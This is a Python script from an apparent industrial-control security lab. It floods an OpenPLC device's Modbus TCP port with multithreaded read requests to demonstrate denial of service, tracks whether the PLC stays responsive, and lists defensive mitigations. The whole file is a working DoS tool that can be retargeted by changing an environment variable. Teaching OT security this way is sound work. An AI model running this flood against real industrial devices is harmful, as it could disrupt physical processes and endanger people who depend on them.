#!/usr/bin/env python3
"""
Lab 6 — Modbus Denial of Service
Floods OpenPLC with Modbus requests using multiple threads.
Demonstrates how unprotected industrial devices are vulnerable to DoS.

Run: python3 scripts/06_dos.py [--threads N] [--duration S]
"""
import os, sys, time, socket, threading, argparse, struct
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP   = os.getenv("PLC_IP",   "192.168.10.10")
PLC_PORT = int(os.getenv("PLC_PORT", "502"))

# Minimal valid Modbus TCP Read Holding Registers packet (10 regs from addr 0)
# MBAP header: TID=0x0001, Protocol=0x0000, Length=0x0006, UnitID=0x01
# PDU: FC=0x03, StartAddr=0x0000, Count=0x000A
MODBUS_READ = bytes([
    0x00, 0x01, 0x00, 0x00, 0x00, 0x06,
    0x01, 0x03, 0x00, 0x00, 0x00, 0x0A
])

stop_flag  = threading.Event()
stats      = {"sent": 0, "errors": 0}
stats_lock = threading.Lock()


def flood_worker():
    while not stop_flag.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((PLC_IP, PLC_PORT))
            while not stop_flag.is_set():
                s.sendall(MODBUS_READ)
                s.recv(256)
                with stats_lock:
                    stats["sent"] += 1
            s.close()
        except Exception:
            with stats_lock:
                stats["errors"] += 1


def plc_alive():
    """Quick check — can we get a valid Modbus response?"""
    try:
        from pymodbus.client import ModbusTcpClient
        c = ModbusTcpClient(PLC_IP, port=PLC_PORT)
        c.timeout = 1
        if c.connect():
            r = c.read_holding_registers(1024, 1, slave=1)  # %MW0 at offset 1024
            c.close()
            return not r.isError()
        return False
    except Exception:
        return False


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--threads",  type=int, default=20, help="Flood threads (default 20)")
    parser.add_argument("--duration", type=int, default=20, help="Duration in seconds (default 20)")
    args = parser.parse_args()

    print(f"\n{Fore.RED}{'='*62}")
    print(f"  Modbus DoS Attack  —  {PLC_IP}:{PLC_PORT}")
    print(f"  Threads: {args.threads}   Duration: {args.duration}s")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    print(f"{Fore.YELLOW}[*] Baseline check — is PLC responsive before attack?{Style.RESET_ALL}")
    if plc_alive():
        print(f"  {Fore.GREEN}✓ PLC responding normally{Style.RESET_ALL}")
    else:
        print(f"  {Fore.RED}[!] PLC not responding before attack — check docker compose ps{Style.RESET_ALL}")
        sys.exit(1)

    print(f"\n{Fore.RED}[*] Starting flood...{Style.RESET_ALL}")
    threads = []
    for _ in range(args.threads):
        t = threading.Thread(target=flood_worker, daemon=True)
        t.start()
        threads.append(t)

    start = time.time()
    try:
        while time.time() - start < args.duration:
            elapsed   = time.time() - start
            rate      = stats["sent"] / max(elapsed, 0.01)
            alive     = plc_alive()
            status    = f"{Fore.GREEN}RESPONDING{Style.RESET_ALL}" if alive else f"{Fore.RED}NOT RESPONDING ← impact!{Style.RESET_ALL}"
            print(f"  t={elapsed:5.1f}s  sent={stats['sent']:6d}  "
                  f"rate={rate:6.0f}/s  PLC: {status}      ",
                  end="\r")
            time.sleep(1)
    except KeyboardInterrupt:
        pass

    stop_flag.set()
    elapsed = time.time() - start
    print(f"\n\n{Fore.YELLOW}[*] Attack ended. Results:{Style.RESET_ALL}")
    print(f"    Packets sent: {stats['sent']}")
    print(f"    Errors:       {stats['errors']}")
    print(f"    Avg rate:     {stats['sent']/elapsed:.0f} req/s")

    print(f"\n{Fore.YELLOW}[*] Post-attack check:{Style.RESET_ALL}")
    if plc_alive():
        print(f"  {Fore.GREEN}✓ PLC still responding (recovered){Style.RESET_ALL}")
    else:
        print(f"  {Fore.RED}✗ PLC not responding (may need restart){Style.RESET_ALL}")
        print(f"    docker compose restart openplc")

    print(f"\n  Mitigations:")
    print("    • Rate limiting on port 502 (iptables / IDS rule)")
    print("    • Connection limit per source IP")
    print("    • Firewall — only whitelist HMI and EWS IPs")
    print("    • Dedicated OT network segment, no direct internet access\n")


if __name__ == "__main__":
    main()
